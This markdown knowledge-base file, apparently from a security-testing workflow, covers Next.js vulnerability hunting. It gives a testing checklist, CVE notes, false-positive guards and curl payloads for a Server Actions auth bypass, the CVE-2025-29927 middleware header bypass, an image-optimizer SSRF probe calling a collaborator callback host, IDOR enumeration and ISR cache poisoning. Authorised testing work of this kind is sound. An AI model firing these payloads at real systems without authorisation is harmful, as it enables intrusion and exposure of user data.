# Next.js / React SSR — tech-stack vuln knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Fingerprinting

```
/_next/image?url=&w=&q=          Image optimizer -- SSRF candidate
/_next/data/BUILD_ID/*.json      Prerendered page data -- IDOR candidate
/__nextjs_original-stack-frame   Debug stack frame endpoint (dev-only)
/_next/static/chunks/            JS bundles -- source map candidate
__NEXT_DATA__ in HTML            SSR props leaked to client
x-nextjs-* response headers      Confirms Next.js
```
Extract build ID: `curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+'` — needed for every `/_next/data/` probe.

## Testing Checklist

1. Get the build ID and Next.js version (via framework JS bundle string match).
2. Check for source-map exposure (`.js.map` files under `/_next/static/chunks/`).
3. Find Server Action IDs in HTML/JS and call them directly without a session — auth enforced only client-side is the headline bug class here.
4. Test middleware-gated routes via `/_next/data/` and via the `x-middleware-subrequest` header bypass (CVE-2025-29927).
5. Test `/_next/image` for SSRF — **status code alone never confirms this**, require an OOB callback or a known-internal-vs-external body diff.
6. Enumerate `/_next/data/BUILD_ID/...json` for other users' IDs (IDOR on prerendered data).
7. Test ISR cache poisoning with a unique marker, confirming BOTH that the marker persisted in a cache AND that it was served to a different client (not just reflection).
8. Confirm `__nextjs_original-stack-frame`/`__nextjs_launch-editor` return 404 (expected in production) before spending time on them — these are dev-only routes.
9. Grep JS bundles for `NEXT_PUBLIC_*` and check `__NEXT_DATA__` for accidentally-exposed non-public server props.

## Technique / Payload Library

**Server Actions auth bypass:**
```bash
curl -s https://$TARGET/ | grep -oP '"action":"[a-f0-9]+"'
curl -s -X POST https://$TARGET/target-page -H "Next-Action: ACTION_ID_HERE" \
  -H "Content-Type: multipart/form-data; boundary=----" -H "Cookie: " \
  --data-raw $'------\r\nContent-Disposition: form-data; name="1"\r\n\r\n[]\r\n------\r\n'
# If it returns data or mutates state without a valid session -> auth is client-side only
```

**Middleware bypass via `x-middleware-subrequest` (CVE-2025-29927):**
```bash
curl -s -o /dev/null -w "%{http_code}" https://$TARGET/admin/dashboard \
  -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
# also try: src/middleware ; pages/_middleware
# 200 on a middleware-gated route = bypassed. Fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3.
```

**`/_next/image` SSRF — FALSE-POSITIVE GUARD:** the optimizer only fetches URLs allowed by
`images.remotePatterns`/`images.domains`; a non-whitelisted `url` returns **400 by default**
(normal allowlist rejection, not a bypass), and a **200** returns an optimized *image*, not the
upstream body — a status code alone never confirms SSRF.
```bash
COLLAB="http://UNIQUE.COLLAB_HOST"
curl -s "https://$TARGET/_next/image?url=$COLLAB/nextjs-ssrf&w=64&q=75"
# confirm only via OOB callback to the unique subdomain, or body-diff known-internal vs known-external.
```
Note: CVE-2024-34351 (GHSA-fr5h-rqp8-mj6g, Next.js 13.4.0–<14.1.1) is a **Server Actions** SSRF
(relative redirect trusting the `Host` header) — NOT a `/_next/image` bug, and does NOT affect
Host-routed providers like Vercel.

**`/_next/data/` IDOR:**
```bash
for ID in 1 2 3 100 1000; do curl -s "https://$TARGET/_next/data/$BUILD_ID/users/$ID.json" | head -3; done
```

**ISR cache poisoning (unique marker, confirm cache persistence, not just reflection):**
```bash
MARK="zqx$(date +%s)"
curl -s "https://$TARGET/blog/test-post?preview=<b>$MARK</b>" -o /dev/null
curl -si "https://$TARGET/blog/test-post" | grep -iE "$MARK|x-nextjs-cache|age:"   # fresh client, clean URL
```

**Debug endpoints (dev-mode only — 404 in prod is normal, not a bypass target):**
```bash
curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/__nextjs_original-stack-frame?isServer=true&errorMessage=test"
```

## Known CVEs (high-signal sample)

- **CVE-2025-29927** — `x-middleware-subrequest` header bypasses middleware entirely (auth/redirect gating). Fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3.
- **CVE-2024-34351** (GHSA-fr5h-rqp8-mj6g) — Server Actions SSRF via `Host`-header-trusting relative redirect, 13.4.0–<14.1.1. Does not affect Host-routed providers (Vercel).

## Known False-Positive Patterns

- `/_next/image` 400 on a non-whitelisted URL = normal allowlist enforcement, not evidence of anything bypassable.
- `/_next/image` 200 ≠ SSRF proof — it returns a transformed image, never the raw upstream body.
- `__nextjs_original-stack-frame`/`__nextjs_launch-editor` 404 in production is EXPECTED — these routes don't exist outside `next dev`. Do not report a 404 as "filtered" or "blocked."
- ISR "poisoning" that's just reflection in your own response (no persistence, no second client seeing it) is not cache poisoning.

## Evidence Requirements

- Server Action bypass: proof the mutation/read happened server-side with no valid session cookie present.
- Middleware bypass: 200 on a genuinely protected route using the subrequest header, contrasted with the same request failing without it.
- SSRF: OOB callback tied to a unique marker, or documented body-diff between known-internal and known-external targets.
- Cache poisoning: the SAME marker retrieved by a second, independent client/session with no query string, plus `x-nextjs-cache`/`age` headers showing a cache hit.

## Related Writeups

- No dedicated Next.js writeup found in `writeups/processed/` as of 2026-11-09.

## Trending additions -- 2026-11-09 -- web research

**New SSRF/middleware-bypass CVEs beyond CVE-2025-29927/CVE-2024-34351 above:**

- **CVE-2026-3125 (`@opennextjs/cloudflare` adapter, CVSS 9.3).** The adapter's `/cdn-cgi/image/`
  handler — meant for local dev only — is reachable in production. Using a BACKSLASH in place of
  a forward slash in the path lets the request skip Cloudflare's edge interception and reach the
  Worker directly: `/cdn-cgi\image/...` style path-normalization mismatch between the edge and the
  Worker runtime. Fixed in `@opennextjs/cloudflare` 1.17.1; Cloudflare also shipped a server-side
  block for the backslash-bypass pattern on `/cdn-cgi` paths globally. Any target identified as
  Next.js-on-Cloudflare-Workers (via OpenNext) should be checked against this specifically — it's
  an adapter-layer bug, not a core Next.js bug, so core-Next.js version checks alone will miss it.
- **CVE-2026-44578 — WebSocket-upgrade SSRF, pre-auth, self-hosted only.** Affects Next.js apps
  using the built-in Node.js server (NOT Vercel-hosted deployments — the advisory explicitly
  excludes those). Test any self-hosted Next.js target's WebSocket upgrade handling path for
  SSRF; irrelevant if you've confirmed the target is Vercel-hosted.
- **CVE-2026-64645 family (three CVSS 8.3 flaws, ranges 12.0.0-15.5.20 and 16.0.0-16.2.10,
  unverified against official advisory at time of writing)** — two SSRF, one middleware-based
  auth bypass via crafted request. Treat as a signal to check the installed version against the
  official Next.js security advisories directly rather than citing the CVE ID as-is.

## Sources

- skills2: `hunt-nextjs/SKILL.md`
- Trending section (web, accessed 2026-11-09):
  - [CVE-2026-3125: OpenNext Cloudflare SSRF](https://github.com/advisories/GHSA-c7mq-gh6q-6q7c) — adapter `/cdn-cgi/image/` backslash bypass.
  - [Next.js WebSocket Upgrade SSRF (CVE-2026-44578)](https://borecraft.com/news/nextjs-cve-2026-44578-ssrf-guide.html) — pre-auth, self-hosted only.
  - [Next.js Vulnerabilities Enable SSRF and Middleware Bypass](https://securityonline.info/nextjs-vulnerabilities-ssrf/) — CVE-2026-64645 family, verify IDs independently.

Cross-refs: `memory/targets/ssrf.md`, `memory/targets/idor.md`, `memory/targets/auth-bypass.md`, `memory/targets/cache-poison.md`.
